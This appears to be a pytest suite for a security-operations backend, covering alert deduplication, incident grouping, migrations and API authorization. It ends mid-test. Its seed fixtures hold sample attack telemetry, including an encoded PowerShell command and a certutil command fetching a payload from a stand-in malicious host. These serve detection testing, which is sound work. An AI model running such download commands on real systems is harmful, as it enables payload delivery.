"""
AutoSOC Days 44 & 45 Comprehensive Verification Suite

Covers:
  1. Migrations 010-012 DDL, ORM parity, live PostgreSQL constraints, FKs & GIN FTS indexes
  2. Alert persistence, deduplication hits/misses, severity escalation, host/TS rules,
     DetectionResult DB replay idempotency, lifecycle transitions, & concurrent races
  3. Incident grouping by (host, rule_family, 900s), anchor policy reversibility,
     terminal state isolation, lifecycle FSM, & concurrent cluster serialization
  4. REST endpoints (/events, /events/{id}, /alerts, /alerts/{id}, /alerts/{id}/status,
     /incidents, /incidents/{id}, /stats/pipeline), FTS search, & `?since=` polling
  5. Fail-closed Auth/RBAC (401/403), rate limit (429), Redis outage fallback,
     and PostgreSQL failure rollback / sanitized 500 error isolation
"""

from __future__ import annotations

import asyncio
from datetime import datetime, timedelta, timezone
from pathlib import Path
import sys
from typing import Any, Dict, List, Optional
from uuid import uuid4

from fastapi.testclient import TestClient
import pytest
from sqlalchemy import create_engine, delete, select, text
from sqlalchemy.exc import IntegrityError, SQLAlchemyError
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import NullPool

BACKEND_ROOT = Path(__file__).resolve().parents[1]
REPO_ROOT = BACKEND_ROOT.parent
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from main import create_app  # noqa: E402
from app.alerts.models import (  # noqa: E402
    AlertDetectionLinkRecord,
    AlertLifecycleHistoryRecord,
    AlertRecord,
)
from app.alerts.repository import (  # noqa: E402
    AlertPersistenceError,
    InvalidAlertTransitionError,
)
from app.alerts.schemas import AlertStatusEnum  # noqa: E402
from app.alerts.service import AlertService  # noqa: E402
from app.auth.rbac import (  # noqa: E402
    AuthenticatedPrincipal,
    AuthRoleEnum,
    get_token_verifier,
)
from app.core.config import Settings, settings  # noqa: E402
from app.core.rate_limit import get_rate_limit_redis_service  # noqa: E402
from app.db.base import Base  # noqa: E402
import app.db.session as db_session_mod  # noqa: E402
from app.db.session import get_db  # noqa: E402
from app.detection.models import DetectionResultRecord  # noqa: E402
from app.detection.schemas import DetectorTypeEnum  # noqa: E402
from app.events.models import NormalizedEvent, RawEventEnvelope  # noqa: E402
from app.events.schemas import NormalizationStatusEnum, SourceTypeEnum  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.incidents.models import (  # noqa: E402
    IncidentAlertRecord,
    IncidentLifecycleHistoryRecord,
    IncidentRecord,
)
from app.incidents.repository import (  # noqa: E402
    IncidentGroupingAnchorPolicy,
    InvalidIncidentTransitionError,
)
from app.incidents.schemas import IncidentStatusEnum  # noqa: E402
from app.incidents.service import IncidentService  # noqa: E402
from app.services.redis_client import RedisRateLimitOutcome, RedisService  # noqa: E402

_MIGRATIONS_DIR = BACKEND_ROOT / "app" / "db" / "migrations"
_TEST_SENSOR_PREFIX = "day44-45-sensor-"


async def _ensure_pg_ready_or_skip() -> str:
    eng = create_async_engine(settings.async_database_uri, poolclass=NullPool)
    try:
        async with eng.connect() as conn:
            await conn.execute(text("SELECT 1"))
        return settings.async_database_uri
    except Exception as exc:
        pytest.skip(f"PostgreSQL unavailable for Day 44-45 live DB tests: {type(exc).__name__}")
    finally:
        await eng.dispose()


async def _init_schema_clean(pg_uri: str, *, repeat: int = 1) -> None:
    """Execute `_init_db_schema` via an ephemeral NullPool engine bound to the active loop."""
    tmp_engine = create_async_engine(pg_uri, poolclass=NullPool)
    orig_engine = db_session_mod.engine
    db_session_mod.engine = tmp_engine
    try:
        for _ in range(repeat):
            await db_session_mod._init_db_schema()
    finally:
        db_session_mod.engine = orig_engine
        await tmp_engine.dispose()


async def _cleanup_day44_45_pg(pg_fac: async_sessionmaker[AsyncSession]) -> None:
    """Remove rows created by this test file in FK RESTRICT-safe child-to-parent order."""
    async with pg_fac() as s:
        ing_ids = list(
            (
                await s.scalars(
                    select(RawEventEnvelope.ingestion_id).where(
                        RawEventEnvelope.sensor_id.like(f"{_TEST_SENSOR_PREFIX}%")
                    )
                )
            ).all()
        )
        if not ing_ids:
            return

        det_ids = list(
            (
                await s.scalars(
                    select(DetectionResultRecord.detection_id).where(
                        DetectionResultRecord.ingestion_id.in_(ing_ids)
                    )
                )
            ).all()
        )
        ev_ids = [
            eid
            for eid in (
                await s.scalars(
                    select(NormalizedEvent.event_id).where(
                        NormalizedEvent.ingestion_id.in_(ing_ids)
                    )
                )
            ).all()
            if eid
        ]
        alert_ids = []
        if det_ids:
            alert_ids = list(
                (
                    await s.scalars(
                        select(AlertDetectionLinkRecord.alert_id).where(
                            AlertDetectionLinkRecord.detection_result_id.in_(det_ids)
                        )
                    )
                ).all()
            )
            if not alert_ids:
                alert_ids = list(
                    (
                        await s.scalars(
                            select(AlertRecord.alert_id).where(
                                AlertRecord.latest_detection_result_id.in_(det_ids)
                            )
                        )
                    ).all()
                )

        inc_ids = []
        if alert_ids:
            inc_ids = [
                iid
                for iid in (
                    await s.scalars(
                        select(IncidentAlertRecord.incident_id).where(
                            IncidentAlertRecord.alert_id.in_(alert_ids)
                        )
                    )
                ).all()
                if iid
            ]
            if not inc_ids:
                inc_ids = [
                    iid
                    for iid in (
                        await s.scalars(
                            select(AlertRecord.incident_id).where(
                                AlertRecord.alert_id.in_(alert_ids)
                            )
                        )
                    ).all()
                    if iid
                ]

        if inc_ids:
            await s.execute(
                delete(IncidentLifecycleHistoryRecord).where(
                    IncidentLifecycleHistoryRecord.incident_id.in_(inc_ids)
                )
            )
            await s.execute(
                delete(IncidentAlertRecord).where(
                    IncidentAlertRecord.incident_id.in_(inc_ids)
                )
            )
        if alert_ids:
            await s.execute(
                delete(AlertLifecycleHistoryRecord).where(
                    AlertLifecycleHistoryRecord.alert_id.in_(alert_ids)
                )
            )
            await s.execute(
                delete(AlertDetectionLinkRecord).where(
                    AlertDetectionLinkRecord.alert_id.in_(alert_ids)
                )
            )
            await s.execute(delete(AlertRecord).where(AlertRecord.alert_id.in_(alert_ids)))
        if inc_ids:
            await s.execute(delete(IncidentRecord).where(IncidentRecord.incident_id.in_(inc_ids)))
        if det_ids:
            await s.execute(
                delete(DetectionResultRecord).where(
                    DetectionResultRecord.detection_id.in_(det_ids)
                )
            )
        await s.execute(
            delete(NormalizedEvent).where(NormalizedEvent.ingestion_id.in_(ing_ids))
        )
        await s.execute(
            delete(RawEventEnvelope).where(RawEventEnvelope.ingestion_id.in_(ing_ids))
        )
        await s.commit()


async def _seed_event_and_detection(
    session: AsyncSession,
    *,
    host: Optional[str] = "wkst-01.corp.local",
    detector_id: str = "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001",
    detector_type: str = DetectorTypeEnum.RULE_SIGMA.value,
    severity: int = 4,
    confidence: float = 0.95,
    event_timestamp: Optional[str] = "2026-12-05T14:00:00Z",
    source_ref_timestamp: Optional[str] = "2026-12-05T14:00:00Z",
    source_ref_host: str = "wkst-01.corp.local",
    command_line: Optional[str] = "powershell.exe -EncodedCommand ZQBjAGgAbwA=",
    domain: Optional[str] = "c2.evil-example.test",
    explanation: Optional[str] = "Matched encoded powershell --token=LeakSecret99",
    rule_metadata: Optional[Dict[str, Any]] = None,
    source_type: str = SourceTypeEnum.SYSMON.value,
    tenant_id: Optional[str] = None,
) -> tuple[NormalizedEvent, DetectionResultRecord]:
    ing_id = str(uuid4())
    ev_id = str(uuid4())
    det_id = str(uuid4())
    raw_body = f'{{"test_id":"{ev_id}"}}'
    now_dt = datetime.now(timezone.utc)

    raw_row = RawEventEnvelope(
        ingestion_id=ing_id,
        source_type=source_type,
        sensor_id=f"{_TEST_SENSOR_PREFIX}01",
        ingest_time="2026-12-05T14:00:01Z",
        raw_hash=compute_raw_hash(raw_body),
        raw_payload=raw_body,
        payload_size_bytes=len(raw_body.encode("utf-8")),
        possible_duplicate=False,
        processing_status="accepted",
        tenant_id=tenant_id,
        received_at=now_dt,
    )
    session.add(raw_row)
    await session.flush()

    norm_row = NormalizedEvent(
        event_id=ev_id,
        raw_envelope_id=raw_row.id,
        ingestion_id=ing_id,
        event_timestamp=event_timestamp or source_ref_timestamp,
        source_type=source_type,
        sensor_id=raw_row.sensor_id,
        event_category="process" if source_type == "sysmon" else "network",
        event_type="process.create" if source_type == "sysmon" else "dns.query",
        host=host,
        user_name="CORP\\jdoe",
        source_ip="10.10.1.25",
        destination_ip="198.51.100.44",
        source_port=51234,
        destination_port=443,
        protocol="tcp",
        process="powershell.exe" if source_type == "sysmon" else None,
        domain=domain,
        command_line=command_line,
        severity=severity,
        tenant_id=tenant_id,
        event_metadata={"tenant_id": tenant_id} if tenant_id else {},
        normalization_status=NormalizationStatusEnum.NORMALIZED.value,
        normalization_errors=[],
        normalization_warnings=[],
        created_at=now_dt,
    )
    session.add(norm_row)
    await session.flush()

    meta = (
        dict(rule_metadata)
        if rule_metadata is not None
        else {
            "rule_id": detector_id,
            "title": "Encoded PowerShell Execution",
            "level": "high",
            "logsource": {"product": "windows", "category": "process_creation"},
        }
    )

    if tenant_id:
        meta["tenant_id"] = tenant_id

    source_ref: Dict[str, Any] = {
        "event_id": ev_id,
        "timestamp": source_ref_timestamp or "2026-12-05T14:00:00Z",
        "host": source_ref_host,
        "event_type": norm_row.event_type,
    }
    if tenant_id:
        source_ref["tenant_id"] = tenant_id

    det_row = DetectionResultRecord(
        detection_id=det_id,
        normalized_event_row_id=norm_row.id,
        source_event_id=ev_id,
        ingestion_id=ing_id,
        source_event_ref=source_ref,
        event_timestamp=event_timestamp,
        detector_type=detector_type,
        detector_id=detector_id,
        detector_version="1.0.0",
        severity=severity,
        confidence=confidence,
        matched_indicators=["powershell -EncodedCommand Bearer SuperSecretTok"],
        evidence=[{"field": "command_line", "value": "Bearer SuperSecretTok", "indicator": "-EncodedCommand"}],
        mitre_tactics=["TA0002"],
        mitre_techniques=["T1059.001"],
        explanation=explanation,
        explanation_data={"matched_fields": ["process.command_line"]},
        rule_metadata=meta,
        tenant_id=tenant_id,
        created_at=now_dt,
        updated_at=now_dt,
    )
    session.add(det_row)
    await session.commit()
    await session.refresh(norm_row)
    await session.refresh(det_row)
    return norm_row, det_row


# ---------------------------------------------------------------------------
# 1. Database Schema, SQL Migrations 010-012 & Live PostgreSQL Parity Tests
# ---------------------------------------------------------------------------


def test_day44_migrations_010_to_012_orm_and_live_pg_parity() -> None:
    """Verify SQLite + live PostgreSQL migrations 010-012 idempotency, constraints & GIN FTS."""
    sync_engine = create_engine("sqlite:///:memory:")
    try:
        Base.metadata.create_all(sync_engine)
        for tbl_name in (
            "alerts",
            "alert_detection_links",
            "alert_lifecycle_history",
            "incidents",
            "incident_alerts",
            "incident_lifecycle_history",
        ):
            assert tbl_name in Base.metadata.tables
    finally:
        sync_engine.dispose()

    sql_010 = (_MIGRATIONS_DIR / "010_create_alerts.sql").read_text(encoding="utf-8")
    sql_011 = (_MIGRATIONS_DIR / "011_create_incidents.sql").read_text(encoding="utf-8")
    sql_012 = (_MIGRATIONS_DIR / "012_add_week7_search_and_fts_indexes.sql").read_text(
        encoding="utf-8"
    )
    assert "uq_adl_detection_result_id" in sql_010
    assert "uq_alerts_dedup_hash" in sql_010
    assert "fk_alerts_incident_id" in sql_011
    assert "idx_incidents_active_cluster" in sql_011
    assert "idx_normalized_events_command_line_fts" in sql_012
    assert "idx_normalized_events_domain_fts" in sql_012

    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        # Repeat _init_db_schema twice idempotently on isolated NullPool
        await _init_schema_clean(pg_uri, repeat=2)

        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)
        try:
            async with fac() as s:
                tbls = set(
                    (
                        await s.scalars(
                            text("SELECT tablename FROM pg_tables WHERE schemaname = 'public'")
                        )
                    ).all()
                )
                assert {
                    "alerts",
                    "alert_detection_links",
                    "alert_lifecycle_history",
                    "incidents",
                    "incident_alerts",
                    "incident_lifecycle_history",
                }.issubset(tbls)

                idxs = set(
                    (
                        await s.scalars(
                            text("SELECT indexname FROM pg_indexes WHERE schemaname = 'public'")
                        )
                    ).all()
                )
                assert {
                    "idx_alerts_updated_at_alert_id",
                    "idx_alerts_status_severity_created",
                    "idx_incidents_active_cluster",
                    "idx_normalized_events_command_line_fts",
                    "idx_normalized_events_domain_fts",
                    "idx_alerts_search_fts",
                    "idx_incidents_search_fts",
                }.issubset(idxs)

                # Verify CHECK constraint rejects invalid alert severity
                with pytest.raises(IntegrityError):
                    await s.execute(
                        text(
                            "INSERT INTO alerts (alert_id, dedup_hash, dedup_bucket, detector_type, "
                            "detector_id, rule_name, severity, host, first_seen, last_seen) "
                            "VALUES (:aid, :dh, 1, 'rule_sigma', 'DET-X', 'Rule', 9, 'h1', NOW(), NOW())"
                        ),
                        {"aid": str(uuid4()), "dh": "a" * 64},
                    )
                    await s.commit()
                await s.rollback()

                # Verify ON DELETE RESTRICT prevents deleting a DetectionResult referenced by an Alert
                norm_row, det_row = await _seed_event_and_detection(s)
                svc = AlertService(min_severity_to_alert=1)
                out = await svc.process_detection_result(s, det_row, norm_row)
                assert out.disposition == "created"
                with pytest.raises(IntegrityError):
                    await s.execute(
                        delete(DetectionResultRecord).where(
                            DetectionResultRecord.detection_id == det_row.detection_id
                        )
                    )
                    await s.commit()
                await s.rollback()
        finally:
            await _cleanup_day44_45_pg(fac)
            await eng.dispose()

    asyncio.run(_run())


# ---------------------------------------------------------------------------
# 2. Alert Deduplication, Replay Idempotency, Concurrency & Redis Fallback
# ---------------------------------------------------------------------------


def test_day45_alert_dedup_replay_escalation_and_lifecycle_live_pg() -> None:
    """Test valid creation, dedup hit/miss, count & max severity, replay, & FSM transitions."""
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        await _init_schema_clean(pg_uri)
        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)
        redis_svc = RedisService()
        await redis_svc.connect()
        created_redis_keys: List[str] = []
        await _cleanup_day44_45_pg(fac)

        try:
            async with fac() as s:
                # Below min_severity skipped cleanly
                norm_low, det_low = await _seed_event_and_detection(s, severity=1)
                svc_sev2 = AlertService(min_severity_to_alert=2)
                low_out = await svc_sev2.process_detection_result(s, det_low, norm_low)
                assert low_out.disposition == "skipped_below_severity"

                # Sentinel host rejected cleanly (never collapses onto "unknown")
                norm_unk, det_unk = await _seed_event_and_detection(
                    s, host="unknown", source_ref_host="unknown", severity=4
                )
                unk_out = await svc_sev2.process_detection_result(s, det_unk, norm_unk)
                assert unk_out.disposition == "skipped_invalid_input"

                # Creation inside 300s bucket (t=14:01:00Z, sev=3) + secret redaction
                n1, d1 = await _seed_event_and_detection(
                    s,
                    host="SRV-EDGE-01.",
                    severity=3,
                    event_timestamp="2026-12-05T14:01:00Z",
                )
                out1 = await svc_sev2.process_detection_result(
                    s, d1, n1, redis_cache=redis_svc
                )
                assert out1.disposition == "created"
                assert out1.alert is not None
                assert out1.alert.host == "srv-edge-01"
                assert out1.alert.detection_count == 1
                assert out1.alert.severity == 3
                assert out1.alert.rule_family == "sigma:windows.process_creation"
                assert "LeakSecret99" not in (out1.alert.explanation or "")
                assert "SuperSecretTok" not in str(out1.alert.evidence)
                if redis_svc.client is not None:
                    rkey = f"autosoc:dedup:alert:{out1.alert.dedup_hash}"
                    created_redis_keys.append(rkey)
                    assert await redis_svc.client.get(rkey) == out1.alert.alert_id
                    ttl = await redis_svc.client.ttl(rkey)
                    assert 1 <= ttl <= 300

                # Replay SAME DetectionResult -> must NOT increment count
                replay_out = await svc_sev2.process_detection_result(
                    s, d1, n1, redis_cache=redis_svc
                )
                assert replay_out.disposition == "replayed"
                assert replay_out.alert is not None
                assert replay_out.alert.alert_id == out1.alert.alert_id
                assert replay_out.alert.detection_count == 1

                # Distinct DetectionResult inside SAME 300s bucket (14:04:00Z) with sev=5 -> count=2, max sev=5
                n2, d2 = await _seed_event_and_detection(
                    s,
                    host="srv-edge-01",
                    severity=5,
                    event_timestamp="2026-12-05T14:04:00Z",
                )
                out2 = await svc_sev2.process_detection_result(
                    s, d2, n2, redis_cache=redis_svc
                )
                assert out2.disposition == "deduplicated"
                assert out2.alert is not None
                assert out2.alert.alert_id == out1.alert.alert_id
                assert out2.alert.detection_count == 2
                assert out2.alert.severity == 5
                assert set(out2.alert.detection_result_ids) == {
                    d1.detection_id,
                    d2.detection_id,
                }

                # Dedup miss: next 300s bucket boundary (14:05:00Z) -> new alert
                n3, d3 = await _seed_event_and_detection(
                    s,
                    host="srv-edge-01",
                    severity=4,
                    event_timestamp="2026-12-05T14:05:00Z",
                )
                out3 = await svc_sev2.process_detection_result(
                    s, d3, n3, redis_cache=redis_svc
                )
                assert out3.disposition == "created"
                assert out3.alert is not None
                assert out3.alert.alert_id != out1.alert.alert_id

                # Alert lifecycle transitions & 409/InvalidAlertTransitionError checks
                from app.alerts.schemas import AlertStatusUpdateRequest

                ack_res = await svc_sev2.update_status(
                    s,
                    out1.alert.alert_id,
                    AlertStatusUpdateRequest(status="acknowledged", reason="Triaging"),  # type: ignore[arg-type]
                    actor="analyst_one",
                )
                assert ack_res is not None
                assert ack_res.transitioned is True
                assert ack_res.current_status == AlertStatusEnum.ACKNOWLEDGED
                assert ack_res.alert.status_updated_by == "analyst_one"

                # Idempotent ack produces no extra history
                idem_res = await svc_sev2.update_status(
                    s,
                    out1.alert.alert_id,
                    AlertStatusUpdateRequest(status="acknowledged"),  # type: ignore[arg-type]
                    actor="analyst_one",
                )
                assert idem_res is not None
                assert idem_res.idempotent is True
                assert idem_res.transitioned is False

                # Stale OCC expected_previous_status fails
                with pytest.raises(InvalidAlertTransitionError):
                    await svc_sev2.update_status(
                        s,
                        out1.alert.alert_id,
                        AlertStatusUpdateRequest(
                            status="closed",  # type: ignore[arg-type]
                            expected_previous_status="open",  # type: ignore[arg-type]
                        ),
                        actor="analyst_one",
                    )

                close_res = await svc_sev2.update_status(
                    s,
                    out1.alert.alert_id,
                    AlertStatusUpdateRequest(status="closed", expected_previous_status="acknowledged"),  # type: ignore[arg-type]
                    actor="analyst_one",
                )
                assert close_res is not None
                assert close_res.current_status == AlertStatusEnum.CLOSED

                # Reopening terminal closed alert rejected
                with pytest.raises(InvalidAlertTransitionError):
                    await svc_sev2.update_status(
                        s,
                        out1.alert.alert_id,
                        AlertStatusUpdateRequest(status="open"),  # type: ignore[arg-type]
                        actor="analyst_one",
                    )
        finally:
            if redis_svc.client is not None and created_redis_keys:
                await redis_svc.client.delete(*created_redis_keys)
            await redis_svc.close()
            await _cleanup_day44_45_pg(fac)
            await eng.dispose()

    asyncio.run(_run())


def test_day45_concurrent_dedup_and_redis_outage_fallback_live_pg() -> None:
    """Verify Redis unavailability & concurrent PG burst produce 1 Alert with exact count."""
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    class BrokenRedis:
        async def get_alert_dedup_mapping(self, dedup_hash: str) -> Any:
            raise ConnectionError("Simulated Redis outage")

        async def set_alert_dedup_mapping(self, *args: Any, **kwargs: Any) -> Any:
            raise TimeoutError("Simulated Redis write timeout")

    async def _run() -> None:
        await _init_schema_clean(pg_uri)
        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)
        await _cleanup_day44_45_pg(fac)

        try:
            # Seed 4 distinct detections in identical bucket + host on broken Redis
            seeded: List[tuple[NormalizedEvent, DetectionResultRecord]] = []
            async with fac() as s:
                for i in range(4):
                    seeded.append(
                        await _seed_event_and_detection(
                            s,
                            host="burst-host-01",
                            severity=2 + (i % 3),
                            event_timestamp="2026-12-05T16:02:00Z",
                        )
                    )

            svc = AlertService(min_severity_to_alert=2)
            broken_redis = BrokenRedis()

            async def _worker(ev_rec: NormalizedEvent, det_rec: DetectionResultRecord) -> str:
                async with fac() as ws:
                    res = await svc.process_detection_result(
                        ws, det_rec, ev_rec, redis_cache=broken_redis
                    )
                    assert res.alert is not None
                    return res.alert.alert_id

            # Concurrent processing of 4 distinct detections + duplicate replay of detection[0]
            alert_ids = await asyncio.gather(
                *[_worker(ev, det) for ev, det in seeded],
                _worker(seeded[0][0], seeded[0][1]),
            )
            assert len(set(alert_ids)) == 1

            async with fac() as check_s:
                row = await check_s.scalar(
                    select(AlertRecord).where(AlertRecord.alert_id == alert_ids[0])
                )
                assert row is not None
                assert row.detection_count == 4
                assert row.severity == 4
                assert len(row.detection_result_ids) == 4
        finally:
            await _cleanup_day44_45_pg(fac)
            await eng.dispose()

    asyncio.run(_run())


# ---------------------------------------------------------------------------
# 3. Incident Grouping, Family Isolation, Window Boundary, Terminal & Concurrency
# ---------------------------------------------------------------------------


def test_day45_incident_grouping_boundaries_families_terminal_and_concurrency() -> None:
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        await _init_schema_clean(pg_uri)
        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)
        await _cleanup_day44_45_pg(fac)

        try:
            alert_svc = AlertService(min_severity_to_alert=2)
            inc_svc = IncidentService(
                grouping_window_seconds=900,
                anchor_policy=IncidentGroupingAnchorPolicy.FIXED_FIRST_SEEN,
            )

            async with fac() as s:
                # Two distinct Sigma rules (same 6d4a8e21-8f2c prefix) with DIFFERENT rule families on same host
                n_ps1, d_ps1 = await _seed_event_and_detection(
                    s,
                    host="inc-host-01",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001",
                    event_timestamp="2026-12-05T10:00:00Z",
                    rule_metadata={"logsource": {"product": "windows", "category": "process_creation"}},
                )
                n_ps2, d_ps2 = await _seed_event_and_detection(
                    s,
                    host="inc-host-01",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002",
                    severity=5,
                    event_timestamp="2026-12-05T10:15:00Z",  # exact +900s inclusive boundary
                    rule_metadata={"logsource": {"product": "windows", "category": "process_creation"}},
                )
                n_dns, d_dns = await _seed_event_and_detection(
                    s,
                    host="inc-host-01",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001",
                    source_type=SourceTypeEnum.ZEEK.value,
                    event_timestamp="2026-12-05T10:01:00Z",
                    rule_metadata={"logsource": {"product": "zeek", "service": "dns"}},
                )
                n_other_host, d_other_host = await _seed_event_and_detection(
                    s,
                    host="inc-host-02",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001",
                    event_timestamp="2026-12-05T10:01:00Z",
                    rule_metadata={"logsource": {"product": "windows", "category": "process_creation"}},
                )
                n_outside, d_outside = await _seed_event_and_detection(
                    s,
                    host="inc-host-01",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003",
                    event_timestamp="2026-12-05T10:15:01Z",  # +901s outside fixed anchor window
                    rule_metadata={"logsource": {"product": "windows", "category": "process_creation"}},
                )

                a1 = (await alert_svc.process_detection_result(s, d_ps1, n_ps1)).record
                a2 = (await alert_svc.process_detection_result(s, d_ps2, n_ps2)).record
                a_dns = (await alert_svc.process_detection_result(s, d_dns, n_dns)).record
                a_h2 = (await alert_svc.process_detection_result(s, d_other_host, n_other_host)).record
                a_out = (await alert_svc.process_detection_result(s, d_outside, n_outside)).record
                assert a1 and a2 and a_dns and a_h2 and a_out

                g1 = await inc_svc.group_alert(s, a1)
                g2 = await inc_svc.group_alert(s, a2)
                g_replay = await inc_svc.group_alert(s, a2)
                g_dns = await inc_svc.group_alert(s, a_dns)
                g_h2 = await inc_svc.group_alert(s, a_h2)
                g_out = await inc_svc.group_alert(s, a_out)

                assert g1.disposition == "created"
                assert g2.disposition == "grouped"
                assert g_replay.disposition == "replayed"
                assert g2.incident.incident_id == g1.incident.incident_id
                assert g2.incident.alert_count == 2
                assert g2.incident.severity == 5
                assert g2.incident.llm_triage_summary is None
                assert g2.incident.llm_recommended_actions == []

                assert g_dns.incident.incident_id != g1.incident.incident_id
                assert g_dns.incident.rule_family == "sigma:zeek.dns"
                assert g_h2.incident.incident_id != g1.incident.incident_id
                assert g_out.incident.incident_id != g1.incident.incident_id  # +901s split cleanly

                # Closed / investigating->false_positive behavior
                from app.incidents.schemas import IncidentStatusUpdateRequest

                with pytest.raises(InvalidIncidentTransitionError):
                    await inc_svc.update_status(
                        s,
                        g_out.incident.incident_id,
                        IncidentStatusUpdateRequest(status="closed"),  # type: ignore[arg-type]
                        actor="lead_analyst",
                    )

                await inc_svc.update_status(
                    s,
                    g_out.incident.incident_id,
                    IncidentStatusUpdateRequest(status="investigating"),  # type: ignore[arg-type]
                    actor="lead_analyst",
                )
                contained = await inc_svc.update_status(
                    s,
                    g_out.incident.incident_id,
                    IncidentStatusUpdateRequest(status="contained"),  # type: ignore[arg-type]
                    actor="lead_analyst",
                )
                assert contained and contained.current_status == IncidentStatusEnum.CONTAINED
                closed = await inc_svc.update_status(
                    s,
                    g_out.incident.incident_id,
                    IncidentStatusUpdateRequest(status="closed"),  # type: ignore[arg-type]
                    actor="lead_analyst",
                )
                assert closed and closed.incident.closed_at is not None

                # New alert right after containment/closure does NOT reopen closed incident
                n_after_close, d_after_close = await _seed_event_and_detection(
                    s,
                    host="inc-host-01",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004",
                    event_timestamp="2026-12-05T10:16:00Z",
                    rule_metadata={"logsource": {"product": "windows", "category": "process_creation"}},
                )
                a_after = (await alert_svc.process_detection_result(s, d_after_close, n_after_close)).record
                assert a_after is not None
                g_after = await inc_svc.group_alert(s, a_after)
                assert g_after.disposition == "created"
                assert g_after.incident.incident_id != g_out.incident.incident_id

                # Concurrent incident creation serialization on same (host, family)
                concurrent_alerts: List[AlertRecord] = []
                for idx in range(3):
                    nx, dx = await _seed_event_and_detection(
                        s,
                        host="conc-inc-host",
                        detector_id=f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d10{10 + idx}",
                        event_timestamp="2026-12-05T18:01:00Z",
                        rule_metadata={"logsource": {"product": "windows", "category": "process_creation"}},
                    )
                    ar = (await alert_svc.process_detection_result(s, dx, nx)).record
                    assert ar is not None
                    concurrent_alerts.append(ar)

            async def _group_worker(ar: AlertRecord) -> str:
                async with fac() as ws:
                    res = await inc_svc.group_alert(ws, ar)
                    return res.incident.incident_id

            grouped_ids = await asyncio.gather(*[_group_worker(ar) for ar in concurrent_alerts])
            assert len(set(grouped_ids)) == 1
        finally:
            await _cleanup_day44_45_pg(fac)
            await eng.dispose()

    asyncio.run(_run())


# ---------------------------------------------------------------------------
# 4. REST Endpoints, FTS Search, Polling `?since=`, RBAC & Rate Limit API Tests
# ---------------------------------------------------------------------------


def test_day45_rest_endpoints_fts_rbac_polling_and_rate_limit_live_pg() -> None:
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    class TestTokenVerifier:
        TOKENS = {
            "tok-readonly": AuthenticatedPrincipal(
                user_id="u-ro",
                username="viewer_ro",
                role=AuthRoleEnum.READ_ONLY,
                tenant_id="default",
            ),
            "tok-analyst": AuthenticatedPrincipal(
                user_id="u-an",
                username="soc_analyst",
                role=AuthRoleEnum.ANALYST,
                tenant_id="default",
            ),
        }

        async def verify_access_token(self, token: str) -> AuthenticatedPrincipal:
            if token not in self.TOKENS:
                raise ValueError("Invalid token")
            return self.TOKENS[token]

    class FakeRateLimitRedis:
        def __init__(self, *, allow: bool = True, retry_after: int = 30) -> None:
            self.allow = allow
            self.retry_after = retry_after

        async def check_rate_limit(
            self, scope: str, *, limit: int, window_seconds: int = 60
        ) -> RedisRateLimitOutcome:
            return RedisRateLimitOutcome(
                allowed=self.allow,
                checked=True,
                remaining=10 if self.allow else 0,
                retry_after_seconds=0 if self.allow else self.retry_after,
            )

    async def _seed_and_build() -> tuple[str, str, str, str]:
        await _init_schema_clean(pg_uri)
        eng = create_async_engine(pg_uri, poolclass=NullPool)
        fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)
        await _cleanup_day44_45_pg(fac)
        try:
            async with fac() as s:
                n_ev, det = await _seed_event_and_detection(
                    s,
                    host="api-host-01",
                    command_line="certutil.exe -urlcache -split -f https://evil.test/payload.exe",
                    domain="beacon.day45-fts.test",
                    event_timestamp="2026-12-05T19:01:00Z",
                    tenant_id="default",
                )
                alert_svc = AlertService(min_severity_to_alert=2)
                inc_svc = IncidentService()
                alert_out = await alert_svc.process_detection_result(s, det, n_ev)
                assert alert_out.record is not None
                inc_out = await inc_svc.group_alert(s, alert_out.record)

                # Second alert updated slightly later for polling `?since=` verification
                n_ev2, det2 = await _seed_event_and_detection(
                    s,
                    host="api-host-02",
                    detector_id="6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002",
                    event_timestamp="2026-12-05T19:02:00Z",
                    tenant_id="default",
                )
                alert_out2 = await alert_svc.process_detection_result(s, det2, n_ev2)
                assert alert_out2.record is not None
                return (
                    str(n_ev.event_id),
                    alert_out.record.alert_id,
                    alert_out2.record.alert_id,
                    inc_out.incident.incident_id,
                )
        finally:
            await eng.dispose()

    ev_id, a1_id, a2_id, inc_id = asyncio.run(_seed_and_build())

    eng = create_async_engine(pg_uri, poolclass=NullPool)
    fac = async_sessionmaker(eng, class_=AsyncSession, expire_on_commit=False)

    async def _override_get_db():
        async with fac() as session:
            yield session

    app_default = create_app()
    app_default.dependency_overrides[get_db] = _override_get_db
    unauth_client = TestClient(app_default)

    # 1. Fail-closed 401 checks (no auth verifier / missing / forged header)
    for path in (
        "/api/v1/alerts",
        f"/api/v1/alerts/{a1_id}",
        "/api/v1/incidents",
        f"/api/v1/incidents/{inc_id}",
        "/api/v1/stats/pipeline",
    ):
        r_unauth = unauth_client.get(path, headers={"X-Role": "admin"})
